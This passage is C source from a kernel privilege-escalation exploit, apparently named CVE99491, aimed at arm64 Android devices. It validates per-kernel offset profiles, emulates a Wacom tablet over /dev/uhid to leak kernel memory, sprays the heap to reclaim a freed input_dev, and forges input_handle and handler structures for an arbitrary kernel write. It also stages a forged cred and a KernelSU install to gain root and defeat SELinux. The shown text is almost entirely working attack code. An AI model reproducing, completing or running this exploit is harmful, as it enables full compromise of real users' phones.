            pj_err(err, errlen, "missing profile key: %s", pj_nums[i].key);
            return -1;
        }
    }
    for (size_t i = 0; i < sizeof(pj_strs) / sizeof(pj_strs[0]); i++) {
        const char *v = (const char *)p + pj_strs[i].off;
        if (!v[0]) {
            pj_err(err, errlen, "missing profile key: %s", pj_strs[i].key);
            return -1;
        }
    }
    if (p->format != 1) {
        pj_err(err, errlen, "unsupported profile format %u", p->format);
        return -1;
    }
    if (strcmp(p->arch, "aarch64") && strcmp(p->arch, "arm64")) {
        pj_err(err, errlen, "unsupported profile arch: %s", p->arch);
        return -1;
    }
    if (sscanf(p->release, "%d.%d", &maj, &min) != 2 || maj < 1 ||
        min < 0) {
        pj_err(err, errlen, "invalid profile release: %s", p->release);
        return -1;
    }
    if (p->page_size < 4096 || p->page_size > 65536) {
        pj_err(err, errlen, "invalid page_size %u", p->page_size);
        return -1;
    }
    if (p->verified > 1) {
        pj_err(err, errlen, "invalid verified flag %u", p->verified);
        return -1;
    }
    if (p->cred_site_low21 > 0x1fffffU) {
        pj_err(err, errlen, "cred_site_low21 out of range");
        return -1;
    }
    if (p->cred_req < 1 || p->cred_req > CVE99491_CRED_MAX) {
        pj_err(err, errlen, "invalid cred_req %u", p->cred_req);
        return -1;
    }
    if (p->cred_bytes == 0 || p->cred_bytes > CVE99491_CRED_MAX ||
        p->cred_rcu_size == 0 ||
        !pj_fits(p->cred_rcu_off, p->cred_rcu_size, p->cred_bytes) ||
        !pj_fits(p->cred_security_off, 8, p->cred_bytes) ||
        !pj_fits(p->cred_uid_off, 4, p->cred_bytes) ||
        !pj_fits(p->cred_euid_off, 4, p->cred_bytes) ||
        !pj_fits(p->cred_securebits_off, 4, p->cred_bytes) ||
        !pj_fits(p->cred_cap_permitted_off, 8, p->cred_bytes) ||
        !pj_fits(p->cred_cap_effective_off, 8, p->cred_bytes) ||
        !pj_fits(p->cred_cap_bset_off, 8, p->cred_bytes) ||
        !pj_fits(p->cred_user_off, 8, p->cred_bytes) ||
        !pj_fits(p->cred_user_ns_off, 8, p->cred_bytes)) {
        pj_err(err, errlen, "cred layout exceeds cred_bytes");
        return -1;
    }
    if (p->ts_off_cred > 65535 || p->ts_off_real_cred > 65535 ||
        p->ts_off_comm > 65535 || p->rq_off_curr > 65535 ||
        p->rq_off_idle > 65535 ||
        p->rq_off_idle < p->rq_off_curr ||
        p->rq_off_idle - p->rq_off_curr > 24) {
        pj_err(err, errlen, "invalid task/rq offsets");
        return -1;
    }
    if (p->input_dev_size == 0 || p->input_dev_size > 4096 ||
        p->input_handle_size == 0 || p->input_handle_size > 4096) {
        pj_err(err, errlen, "invalid input_dev/input_handle size");
        return -1;
    }
    if (p->c_off_p > p->c_off_d ||
        p->c_off_scratch > p->c_off_fake ||
        !pj_fits(p->c_off_h, p->input_handle_size, 4096) ||
        !pj_fits(p->c_off_d, p->input_dev_size, 4096) ||
        !pj_fits(p->c_off_e, 16, 4096) ||
        !pj_fits(p->c_off_fake, p->cred_bytes, 4096) ||
        !pj_fits(p->input_handler_event_off, 8,
                 (unsigned long long)(p->c_off_d - p->c_off_p))) {
        pj_err(err, errlen, "payload layout exceeds the input_buf");
        return -1;
    }
    regions[0][0] = p->c_off_h;
    regions[0][1] = p->c_off_h + p->input_handle_size;
    regions[1][0] = p->c_off_p;
    regions[1][1] = p->c_off_d;
    regions[2][0] = p->c_off_d;
    regions[2][1] = p->c_off_d + p->input_dev_size;
    regions[3][0] = p->c_off_e;
    regions[3][1] = p->c_off_e + 16;
    regions[4][0] = p->c_off_scratch;
    regions[4][1] = p->c_off_fake;
    regions[5][0] = p->c_off_fake;
    regions[5][1] = p->c_off_fake + p->cred_bytes;
    for (size_t i = 0; i < 6; i++) {
        for (size_t j = i + 1; j < 6; j++) {
            if (pj_overlap(regions[i][0], regions[i][1],
                           regions[j][0], regions[j][1])) {
                pj_err(err, errlen, "payload regions overlap");
                return -1;
            }
        }
    }
    if (!pj_fits(p->input_handle_events_off, 8, p->input_handle_size) ||
        !pj_fits(p->input_handle_dev_off, 8, p->input_handle_size) ||
        !pj_fits(p->input_handle_handler_off, 8, p->input_handle_size)) {
        pj_err(err, errlen, "input_handle layout exceeds input_handle_size");
        return -1;
    }
    for (size_t i = 0; i < sizeof(dev_offs) / sizeof(dev_offs[0]); i++) {
        if (!pj_fits(dev_offs[i][0], dev_offs[i][1], p->input_dev_size)) {
            pj_err(err, errlen, "input_dev field exceeds input_dev_size");
            return -1;
        }
    }
    if (p->uhid_input_buf_data_off > 4096 ||
        p->uhid_rd_data_off > 4096 ||
        p->input_handler_event_off > 4096 ||
        p->absinfo_size < 16 || p->absinfo_size > 64) {
        pj_err(err, errlen, "invalid uhid/input handler offsets");
        return -1;
    }
    if (p->selinux_initialized_off < p->selinux_enforcing_off ||
        p->selinux_initialized_off >= 4) {
        pj_err(err, errlen, "unsupported selinux_state layout");
        return -1;
    }
    {
        unsigned want = (maj < 6 || (maj == 6 && min < 4)) ? 2u : 1u;

        if (p->selinux_initialized_off != want) {
            pj_err(err, errlen,
                   "selinux_initialized_off must be %u for %s (got %u)",
                   want, p->release, p->selinux_initialized_off);
            return -1;
        }
    }
    {
        const char *dom = p->selinux_shell_domain;
        size_t dn = strlen(dom);

        if (dn < 8 || dn >= sizeof(p->selinux_shell_domain) ||
            strncmp(dom, "u:r:", 4) != 0 ||
            strcmp(dom + dn - 3, ":s0") != 0) {
            pj_err(err, errlen, "invalid selinux_shell_domain");
            return -1;
        }
        for (size_t i = 4; i + 3 < dn; i++) {
            char c = dom[i];

            if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '_' || c == '.')) {
                pj_err(err, errlen, "invalid selinux_shell_domain");
                return -1;
            }
        }
    }
    if (p->pm_binder_lib[0] || p->pm_service[0] || p->pm_interface[0]) {
        if (!p->pm_binder_lib[0] || !p->pm_service[0] ||
            !p->pm_interface[0] ||
            p->pm_txn_get_application_info < 1 ||
            p->pm_txn_get_application_info > 0xffff ||
            p->pm_txn_get_package_info < 1 ||
            p->pm_txn_get_package_info > 0xffff ||
            p->pm_user_id > 999) {
            pj_err(err, errlen, "invalid PackageManager binder ABI values");
            return -1;
        }
    }
    if (p->spray_pairs < 1 || p->spray_pairs > CVE99491_SPRAY_PAIRS_MAX ||
        p->spray_len < 256 || p->spray_len > 65536 ||
        p->spray_len + (udp ? 48u : 0u) < p->input_dev_size) {
        pj_err(err, errlen, "invalid spray geometry");
        return -1;
    }
    if (p->spray_burst_min < 32 || p->spray_burst_min > 65536 ||
        p->spray_burst_step < 8 || p->spray_burst_step > 4096 ||
        p->spray_wait_ms > 5000 ||
        p->spray_hold_wait_ms > 10000 ||
        p->spray_fill < 1 || p->spray_fill > 4096 ||
        p->spray_trigger_rounds < 1 || p->spray_trigger_rounds > 16 ||
        p->spray_respray_rounds < 1 || p->spray_respray_rounds > 64 ||
        p->spray_cpu > 63 ||
        p->spray_count < 1 || p->spray_count > 65536 ||
        p->spray_spread_ms > 10000 ||
        (p->spray_skb_req &&
         (p->spray_skb_req < p->spray_len || p->spray_skb_req > 8192))) {
        pj_err(err, errlen, "invalid reclaim knobs");
        return -1;
    }
    if (p->uhid_serial_read_base_off > p->uhid_waitq_self ||
        (p->uhid_waitq_self - p->uhid_serial_read_base_off) % 4 != 0 ||
        p->uhid_worker_func_off < p->uhid_worker_off ||
        p->uhid_worker_func_off < p->uhid_serial_read_base_off ||
        (p->uhid_worker_func_off - p->uhid_serial_read_base_off) % 4 != 0 ||
        p->uhid_outq_off < p->uhid_waitq_head_off ||
        p->uhid_outq_off - p->uhid_waitq_head_off != 4 ||
        p->uhid_waitq_self >= p->uhid_waitq_head_off ||
        p->uhid_worker_func_off - p->uhid_worker_off < 8 ||
        p->uhid_worker_func_off - p->uhid_worker_off > 96) {
        pj_err(err, errlen, "invalid uhid leak indices");
        return -1;
    }
    return 0;
}
static int profile_load(const char *path, struct cve99491_profile *p,
                        char *err, size_t errlen) {
    FILE *f;
    char *buf;
    size_t n;
    int rc;

    f = fopen(path, "rb");
    if (!f) {
        pj_err(err, errlen, "cannot open %s: %s", path, strerror(errno));
        return -1;
    }
    buf = malloc(64 * 1024 + 1);
    if (!buf) {
        fclose(f);
        pj_err(err, errlen, "out of memory reading %s", path);
        return -1;
    }
    n = fread(buf, 1, 64 * 1024, f);
    if (ferror(f)) {
        pj_err(err, errlen, "cannot read %s", path);
        fclose(f);
        free(buf);
        return -1;
    }
    if (!feof(f)) {
        pj_err(err, errlen, "profile %s is too large", path);
        fclose(f);
        free(buf);
        return -1;
    }
    fclose(f);
    buf[n] = 0;
    rc = profile_parse(buf, n, p, err, errlen);
    free(buf);
    if (rc == 0) {
        /* Missing pm_* keys fall back to the known-good values, with an
         * explicit warning so the fallback is never mistaken for a
         * profile-verified ABI. */
        if (cve99491_profile_pm_assumed(p))
            fprintf(stderr, "[!] pm_* missing in profile; using ASSUMED "
                    "defaults\n");
        /* Optional reclaim knobs: a profile may omit them and keep these
         * generic defaults instead of failing. */
        if (!p->spray_burst_min)
            p->spray_burst_min = 512;
        if (!p->spray_burst_step)
            p->spray_burst_step = 64;
        if (!p->spray_hold_wait_ms)
            p->spray_hold_wait_ms = 10000;
        if (!p->spray_fill)
            p->spray_fill = 64;
        if (!p->spray_trigger_rounds)
            p->spray_trigger_rounds = 4;
        if (!p->spray_respray_rounds)
            p->spray_respray_rounds = 3;
        rc = profile_validate(p, err, errlen);
    }
    return rc;
}

static int profile_check_runtime(const struct cve99491_profile *p,
                                 char *err, size_t errlen) {
    struct utsname u;
    long page = sysconf(_SC_PAGESIZE);

    if (uname(&u) != 0) {
        pj_err(err, errlen, "uname failed");
        return -1;
    }
    if (strcmp(u.release, p->release)) {
        pj_err(err, errlen, "profile release %s does not match running %s",
               p->release, u.release);
        return -1;
    }
    {
        int arch_ok = !strcmp(u.machine, p->arch) ||
            ((!strcmp(p->arch, "arm64") || !strcmp(p->arch, "aarch64")) &&
             (!strcmp(u.machine, "arm64") || !strcmp(u.machine, "aarch64")));

        if (!arch_ok) {
            pj_err(err, errlen, "profile arch %s does not match machine %s",
                   p->arch, u.machine);
            return -1;
        }
    }
    if (page <= 0 || (unsigned long)page != p->page_size) {
        pj_err(err, errlen, "profile page_size %u does not match %ld",
               p->page_size, page);
        return -1;
    }
    return 0;
}

/* --- KSU path validation and CLI/env overrides ----------------------- */

static int path_has_dotdot(const char *p) {
    const char *q = p;

    while ((q = strstr(q, "..")) != NULL) {
        if ((q == p || q[-1] == '/') && (q[2] == 0 || q[2] == '/'))
            return 1;
        q += 2;
    }
    return 0;
}

/* Absolute path under `prefix`; allow_equal also accepts the prefix itself. */
static int path_under(const char *p, const char *prefix, int allow_equal) {
    size_t n = strlen(prefix);

    if (!p[0] || p[0] != '/' || path_has_dotdot(p))
        return 0;
    if (strncmp(p, prefix, n) != 0)
        return 0;
    if (p[n] == 0)
        return allow_equal;
    if (prefix[n - 1] == '/' || p[n] == '/')
        return 1;
    return 0;
}

static int rel_path_ok(const char *p) {
    if (!p[0] || p[0] == '/' || path_has_dotdot(p))
        return 0;
    return 1;
}

static int simple_name_ok(const char *p) {
    if (!p[0] || strchr(p, '/') || strlen(p) > 63)
        return 0;
    return 1;
}

static int package_name_ok(const char *p) {
    size_t n = strlen(p);

    if (n < 3 || n > 95)
        return 0;
    for (size_t i = 0; i < n; i++) {
        char c = p[i];
        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '.' || c == '_'))
            return 0;
    }
    return 1;
}

static int profile_paths_validate(const struct cve99491_profile *p,
                                  char *err, size_t errlen) {
    if (!path_under(p->ksu_workdir, "/data/local/tmp/", 0)) {
        pj_err(err, errlen, "ksu_workdir must be under /data/local/tmp/");
        return -1;
    }
    if (!path_under(p->ksu_ksud_path, "/data/adb/", 0)) {
        pj_err(err, errlen, "ksu_ksud_path must be under /data/adb/");
        return -1;
    }
    if (!path_under(p->ksu_ksu_bin_dir, "/data/adb/", 0)) {
        pj_err(err, errlen, "ksu_ksu_bin_dir must be under /data/adb/");
        return -1;
    }
    if (!path_under(p->ksu_modules_dir, "/data/adb/", 0)) {
        pj_err(err, errlen, "ksu_modules_dir must be under /data/adb/");
        return -1;
    }
    if (!path_under(p->ksu_manager_apk_root, "/data/app", 1)) {
        pj_err(err, errlen, "ksu_manager_apk_root must be /data/app");
        return -1;
    }
    if (!package_name_ok(p->ksu_manager)) {
        pj_err(err, errlen, "invalid ksu_manager package name");
        return -1;
    }
    if (!simple_name_ok(p->ksu_module_name)) {
        pj_err(err, errlen, "invalid ksu_module_name");
        return -1;
    }
    if (!simple_name_ok(p->ksu_ksud_name)) {
        pj_err(err, errlen, "invalid ksu_ksud_name");
        return -1;
    }
    if (!rel_path_ok(p->ksu_lib_subpath) ||
        !rel_path_ok(p->ksu_lib_subpath_v8a)) {
        pj_err(err, errlen, "invalid KSU lib subpath");
        return -1;
    }
    return 0;
}

/* Bounded copy used by the CLI/env KSU-path overrides. */
static int profile_override_str(char *dst, size_t cap, const char *v) {
    size_t n;

    if (!v || !*v)
        return -1;
    n = strlen(v);
    if (n >= cap)
        return -1;
    memcpy(dst, v, n + 1);
    return 0;
}
/* Persistent progress log (survives a reboot).
 *
 * Every line carries wall-clock, monotonic-since-run-start and the boot id.
 * Without them a tool.log cannot be split into runs, nor tied to the boot or
 * the binary that produced it -- which is exactly why field attribution
 * stalled: two runs looked identical, and the 20:44 reboot could
 * not be matched against any run (its last_kmsg turned out to be a byte
 * copy of the 02:15 one).
 *
 * The boot id is read once and cached: /proc/sys/kernel/random/boot_id is
 * cheap, but plog() runs on the failure path too and must not allocate or
 * block.  g_log_boot stays "?" when unreadable, which is itself informative.
 */
static int g_logfd = -1;
static char g_log_boot[40] = "?";
static long g_log_t0 = -1;
static long now_ms(void);   /* defined below; plog() needs it */

static void plog_boot_id(void) {
    FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");

    if (!f)
        return;
    if (fgets(g_log_boot, sizeof(g_log_boot), f) == NULL)
        snprintf(g_log_boot, sizeof(g_log_boot), "?");
    fclose(f);
    g_log_boot[strcspn(g_log_boot, "\n")] = '\0';
}

static void plog(const char *fmt, ...) {
    char b[256], line[448], wall[24] = "?";
    va_list ap;
    int n, m;
    struct timespec ts;

    if (g_logfd < 0) {
        g_logfd = open(g_run_log,
                       O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (g_logfd < 0)
            return;
        plog_boot_id();
        if (g_log_t0 < 0)
            g_log_t0 = now_ms();
    }
    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n <= 0)
        return;
    if (clock_gettime(CLOCK_REALTIME, &ts) == 0) {
        struct tm tm;

        if (localtime_r(&ts.tv_sec, &tm) != NULL)
            strftime(wall, sizeof(wall), "%H:%M:%S", &tm);
    }
    /* Two clocks on purpose.  wall is what an operator reads and matches
     * against a bugreport; +ms is monotonic-since-run-start, so it still
     * orders lines when the device clock steps mid run (field logs showed
     * exactly that, which made "which run is this" unanswerable). */
    m = snprintf(line, sizeof(line), "[%s +%ldms b=%.8s] %s", wall,
                 now_ms() - g_log_t0, g_log_boot, b);
    if (m > 0)
        (void)!write(g_logfd, line, (size_t)(m > (int)sizeof(line) - 1
                                              ? (int)sizeof(line) - 1 : m));
    (void)fsync(g_logfd);
}
#define PLOG(...) plog(__VA_ARGS__)

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Full-event INPUT2 write for the anchor: report id 1, InRange at data[1],
 * and the 4096-byte payload (fake structures live at fixed data offsets). */
static int uhid_input2(int fd, const unsigned char *payload, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    if (payload)
        memcpy(ev.u.input2.data, payload, sizeof(ev.u.input2.data));
    ev.u.input2.data[0] = 0x01;           /* report id 1 */
    ev.u.input2.data[1] = inrange ? 1 : 0;/* InRange */
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Raw INPUT2 write with an explicit report payload (pad trigger). */
static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

/* Wait until the uhid queue drains (two consecutive EAGAIN reads). */
static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

/* Descriptor: Digitizer/Pen with ToolSerial usage at array index `index`.
 * The 32-bit field reads uhid_device + 88 + 4*index in
 * wacom_wac_pen_serial_enforce(). */
static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,           /* Usage Maximum (patched) */
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

/* --- evdev node discovery ------------------------------------------- */

#define MAXEV 128
static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

/* Match one evdev node by its unique uhid phys string. */
static int event_phys_matches(const char *path, const char *phys) {
    char buf[64];
    int fd, rc;

    if (!phys || !*phys)
        return 1;
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return 0;
    memset(buf, 0, sizeof(buf));
    rc = ioctl(fd, EVIOCGPHYS(sizeof(buf) - 1), buf);
    close(fd);
    return rc >= 0 && !strcmp(buf, phys);
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms, const char *phys) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            char path[32];

            snprintf(path, sizeof(path), "/dev/input/%s", cur[i]);
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if ((phys && *phys) || !seen) {
                if (event_phys_matches(path, phys)) {
                    snprintf(out, outsz, "%s", path);
                    return 0;
                }
            }
        }
        usleep(10000);
    }
    return -1;
}

/* Read one MSC_SERIAL value from an open evdev fd (non-blocking). */
static int evdev_number(const char *name) {
    int n = 0;
    const char *p = name;

    while (*p && (*p < '0' || *p > '9'))
        p++;
    while (*p >= '0' && *p <= '9')
        n = n * 10 + (*p++ - '0');
    return n;
}

/*
 * The wacom probe allocates pen/touch/pad inputs but registers only the
 * type present in the descriptor; the touch node is named "... Finger".
 * Open it before the pad is created so its evdev handle keeps the touch
 * input_dev alive until our close() performs the kfree.
 */
static int find_touch_node(const char old[MAXEV][16], int nold,
                           char *out, size_t outsz, char *nm, size_t nmsz) {
    char cur[MAXEV][16], fresh[MAXEV][16];
    char first_path[32] = "", first_name[64] = "";
    int n = list_events(cur), m = 0;

    for (int i = 0; i < n; i++) {
        int seen = 0;

        for (int j = 0; j < nold; j++)
            if (!strcmp(cur[i], old[j])) {
                seen = 1;
                break;
            }
        if (!seen && m < MAXEV)
            snprintf(fresh[m++], 16, "%s", cur[i]);
    }
    for (int i = 0; i < m; i++)
        for (int j = i + 1; j < m; j++)
            if (evdev_number(fresh[j]) < evdev_number(fresh[i])) {
                char t[16];

                snprintf(t, sizeof(t), "%s", fresh[i]);
                snprintf(fresh[i], sizeof(fresh[i]), "%s", fresh[j]);
                snprintf(fresh[j], sizeof(fresh[j]), "%s", t);
            }
    for (int i = 0; i < m; i++) {
        char path[32], phys[64] = "", name[64] = "";
        int fd;

        snprintf(path, sizeof(path), "/dev/input/%s", fresh[i]);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        ioctl(fd, EVIOCGPHYS(sizeof(phys) - 1), phys);
        ioctl(fd, EVIOCGNAME(sizeof(name) - 1), name);
        close(fd);
        if (strcmp(phys, PHYS_COMMON) != 0)
            continue;
        if (!first_path[0]) {
            snprintf(first_path, sizeof(first_path), "%s", path);
            snprintf(first_name, sizeof(first_name), "%s", name);
        }
        if (strstr(name, "Finger") || strstr(name, "touch")) {
            snprintf(out, outsz, "%s", path);
            snprintf(nm, nmsz, "%s", name);
            return 0;
        }
    }
    if (first_path[0]) {
        snprintf(out, outsz, "%s", first_path);
        snprintf(nm, nmsz, "%s", first_name);
        return 0;
    }
    return -1;
}

/*
 * Close-watch on the touch evdev inode.  The evdev node is deleted when the
 * UHID device is destroyed, but the inode stays alive through our fd and
 * the watch; when InputReader closes its own fd the VFS emits
 * IN_CLOSE_WRITE/NOWRITE to this watch.  That is a userspace-only
 * (non-tracefs) signal for "our close is now the last reference".
 */
struct evdev_close_watch {
    int fd;
    int wd;
};

static int evdev_watch_open(struct evdev_close_watch *w, const char *path) {
    w->fd = inotify_init1(IN_NONBLOCK | IN_CLOEXEC);
    w->wd = -1;
    if (w->fd < 0)
        return -1;
    w->wd = inotify_add_watch(w->fd, path,
                              IN_CLOSE_WRITE | IN_CLOSE_NOWRITE);
    if (w->wd < 0) {
        close(w->fd);
        w->fd = -1;
        return -1;
    }
    return 0;
}

static int evdev_watch_drain(struct evdev_close_watch *w) {
    char buf[4096];
    int closes = 0;

    for (;;) {
        ssize_t n = read(w->fd, buf, sizeof(buf));

        if (n <= 0)
            break;
        for (char *q = buf; q < buf + n;) {
            struct inotify_event *e = (struct inotify_event *)q;

            if (e->mask & (IN_CLOSE_WRITE | IN_CLOSE_NOWRITE))
                closes++;
            q += sizeof(*e) + e->len;
        }
    }
    return closes;
}

static int evdev_watch_wait(struct evdev_close_watch *w, long timeout_ms,
                            long *elapsed) {
    long t0 = now_ms(), dl = t0 + timeout_ms;
    int closes = 0;

    while (now_ms() < dl && !closes) {
        struct pollfd p = { .fd = w->fd, .events = POLLIN };
        long left = dl - now_ms();
        int pr;

        if (left < 0)
            left = 0;
        pr = poll(&p, 1, (int)left);
        if (pr <= 0)
            break;
        closes = evdev_watch_drain(w);
    }
    if (closes) {
        /* InputReader may own more than one fd; give the rest a moment
         * and return the number of observed closes (0 = none). */
        usleep(500000);
        closes += evdev_watch_drain(w);
    }
    if (elapsed)
        *elapsed = now_ms() - t0;
    return closes;
}

static void evdev_watch_close(struct evdev_close_watch *w) {
    if (w->fd >= 0) {
        if (w->wd >= 0)
            (void)inotify_rm_watch(w->fd, w->wd);
        close(w->fd);
        w->fd = -1;
        w->wd = -1;
    }
}

static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    struct input_event ev;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            usleep(5000);
        else
            usleep(5000);
    }
    return -1;
}

/* Drop queued evdev events, then send a report and read the leaked word. */
static int leak_read(int uhidfd, int evfd, const unsigned char *payload,
                     int inrange, unsigned *val) {
    struct input_event ev;
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input2(uhidfd, payload, inrange) < 0)
        return -1;
    return read_msc_serial(evfd, val, 500);
}

/* --- fake-structure payloads ----------------------------------------- */

static void put64(unsigned char *p, unsigned long long v) { memcpy(p, &v, 8); }
static void put32(unsigned char *p, unsigned v) { memcpy(p, &v, 4); }
static void put16(unsigned char *p, unsigned v) { memcpy(p, &v, 2); }

/*
 * Fake objects in the anchor input_buf.  The reclaimed touch input_dev
 * (kmem-2k, evbit=EV_SW) is walked by the pad MUTE report:
 *
 *   input_pass_values(dev2k)
 *     -> dev2k->grab = H (fake input_handle, handle_events =
 *        input_handle_events_default -- an exact KCFI type match)
 *     -> H->handler = P (fake input_handler, event = input_inject_event)
 *     -> input_inject_event(H, type, code, value) uses H->dev = D
 *     -> D->evbit gates the type, D->grab == NULL, D->event == NULL
 *     -> input_handle_event(D) -> input_event_dispose(D)
 *     -> D->vals[D->num_vals++] = {type, code, value}
 *
 * D->vals is an arbitrary kernel pointer, so one pre-filled entry writes
 * 8 controlled bytes anywhere.  A trailing EV_SYN/SYN_REPORT entry that
 * the kernel appends to the 2k vals array only reaches D if EV_SYN is
 * set in D->evbit; otherwise it is dropped by input_inject_event's
 * is_event_supported(type, dev->evbit, EV_MAX) gate.
 */
/* The forged cred rides inside every subsequent chain payload, so a
 * single anchor can both host the chain objects and hold the cred. */
static unsigned char g_cred_blob[CVE99491_CRED_MAX];
static int g_cred_blob_on;

static void build_chain_payload_ex(unsigned char *buf, unsigned long long base,
                                   unsigned long long slide,
                                   unsigned long long target,
                                   unsigned long long vals_target,
                                   unsigned etype, unsigned ecode, int evalue,
                                   unsigned abs_code) {
    memset(buf, 0, 4096);
    unsigned long long d = base + UHID_DATA_OFF;
    unsigned long long pa = d + C_OFF_P;
    unsigned long long da = d + C_OFF_D;
    unsigned char *h = buf + C_OFF_H;
    put64(h + IH_DEV_OFF, da);               /* handle->dev = D */
    put64(h + IH_HANDLER_OFF, pa);           /* handle->handler = P */
    /* handle_events only exists from 6.12 on (input_handle grew a
     * handle_events member at +40; 6.6 has no such member and
     * input_pass_values there calls handler->events / handler->event
     * instead -- verified by disassembly: older layouts read
     * handle->handler(+32) then handler->events(+16)/event(+8), never handle+0).
     *
     * On 6.6 the profile carries input_handle_events_off = 0, so
     * writing unconditionally would store the function pointer over
     * handle->private (+0).  The kernel never reads that field on the
     * chain path, so it was harmless -- but it is also pointless, and a
     * store into a field the kernel does own is exactly the kind of thing
     * that turns into a crash the day some other path starts reading it.
     * Skip the store when the offset is the 0 placeholder. */
